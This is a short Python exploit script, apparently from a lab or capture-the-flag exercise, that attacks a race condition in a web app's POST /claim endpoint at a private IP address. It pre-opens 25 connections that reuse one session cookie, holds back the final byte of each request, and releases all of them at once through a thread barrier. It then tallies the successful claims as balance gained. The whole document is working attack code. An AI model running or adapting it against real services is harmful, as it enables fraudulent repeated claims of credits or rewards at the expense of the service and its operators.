#!/usr/bin/env python3
import socket, threading

HOST, PORT = "10.64.152.45", 3000
PATH   = "/claim"
COOKIE = "connect.sid=s%3ApwASXsFNREBWn31C9ybGFIzhaLQ-6ZDl.8OVP%2FuRTAkIDX8Wq3tfn0%2BN4vb88NiIvHzLqSSTxL5w"
N      = 25

req = (
    f"POST {PATH} HTTP/1.1\r\n"
    f"Host: {HOST}:{PORT}\r\n"
    f"Cookie: {COOKIE}\r\n"
    f"Content-Length: 0\r\n"
    f"Connection: close\r\n"
    f"\r\n"
).encode()
head, tail = req[:-1], req[-1:]

# prime every socket up front, single threaded, so thread start cost is out of the window
socks = []
for _ in range(N):
    s = socket.create_connection((HOST, PORT), timeout=15)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(head)
    socks.append(s)

barrier = threading.Barrier(N)
out = [None] * N

def fire(i):
    s = socks[i]
    barrier.wait()
    s.sendall(tail)
    buf = b""
    while True:
        d = s.recv(4096)
        if not d:
            break
        buf += d
    s.close()
    status = buf.split(b"\r\n", 1)[0].decode(errors="replace")
    body   = buf.split(b"\r\n\r\n", 1)[-1].decode(errors="replace")[:160]
    out[i] = (status, body)

ts = [threading.Thread(target=fire, args=(i,)) for i in range(N)]
[t.start() for t in ts]
[t.join() for t in ts]

wins = sum(1 for s, _ in out if s and "200" in s)
for i, (status, body) in enumerate(out):
    print(f"[{i}] {status}\n    {body}")
print(f"\nwins: {wins}  balance gained: {wins * 50}")
